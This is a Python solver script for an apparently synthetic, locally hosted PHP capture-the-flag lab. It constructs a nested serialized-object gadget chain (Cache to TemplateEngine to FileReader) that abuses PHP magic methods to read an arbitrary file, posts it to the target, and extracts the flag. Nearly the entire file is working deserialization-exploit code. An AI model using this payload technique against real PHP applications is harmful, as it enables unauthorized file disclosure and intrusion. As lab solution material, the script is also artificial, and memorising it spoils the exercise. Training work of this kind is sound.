#!/usr/bin/env python3
"""Solver for the synthetic self-hosted PHP multi-step POP chain lab.

Builds a nested serialized object:
  Cache (__destruct -> engine->render())
    -> TemplateEngine (render concatenates template -> __toString)
      -> FileReader (__toString -> file_get_contents(filename))

Prints only flag SHA-256 by default; plaintext never stored in repo.
"""
from __future__ import annotations

import argparse
import hashlib
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


def build_payload(flag_path: str) -> str:
    p_cache = "\x00Cache\x00engine"
    p_engine = "\x00TemplateEngine\x00template"
    p_reader = "\x00FileReader\x00filename"
    inner = (
        'O:10:"FileReader":1:{'
        f's:{len(p_reader)}:"{p_reader}";s:{len(flag_path)}:"{flag_path}";'
        '}'
    )
    engine = (
        'O:14:"TemplateEngine":1:{'
        f's:{len(p_engine)}:"{p_engine}";{inner}'
        '}'
    )
    return (
        'O:5:"Cache":1:{'
        f's:{len(p_cache)}:"{p_cache}";{engine}'
        '}'
    )


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--url", default="http://127.0.0.1:8082/")
    default_flag = str(Path.home() / "ctf-lab" / "challenges" / "php-pop-chain-lab" / "flag2.txt")
    ap.add_argument("--flag-path", default=os.environ.get("PHP_POP_FLAG_PATH", default_flag))
    ap.add_argument("--expected-sha256", default="")
    ap.add_argument("--print-flag", action="store_true", help="debug only; never enable for tracked logs")
    args = ap.parse_args()

    payload = build_payload(args.flag_path)
    data = urllib.parse.urlencode({"cache": payload}).encode("utf-8")
    req = urllib.request.Request(args.url, data=data, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            body = resp.read().decode("utf-8", "replace")
            status = resp.status
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        status = exc.code

    print(f"http_status={status}")
    print(f"payload_sha256={hashlib.sha256(payload.encode()).hexdigest()}")
    fm = re.search(r"flag\{[^}]+\}", body)
    if not fm:
        print("NO_FLAG_IN_RESPONSE")
        excerpt = re.sub(r"\s+", " ", body)[:200]
        print("response_excerpt:", excerpt)
        return 1
    flag = fm.group(0)
    digest = hashlib.sha256(flag.encode("utf-8")).hexdigest()
    print(f"flag_sha256={digest}")
    if args.expected_sha256:
        ok = digest == args.expected_sha256.lower()
        print(f"matches_expected={ok}")
        if not ok:
            return 1
    if args.print_flag:
        print(flag)
    return 0


if __name__ == "__main__":
    sys.exit(main())
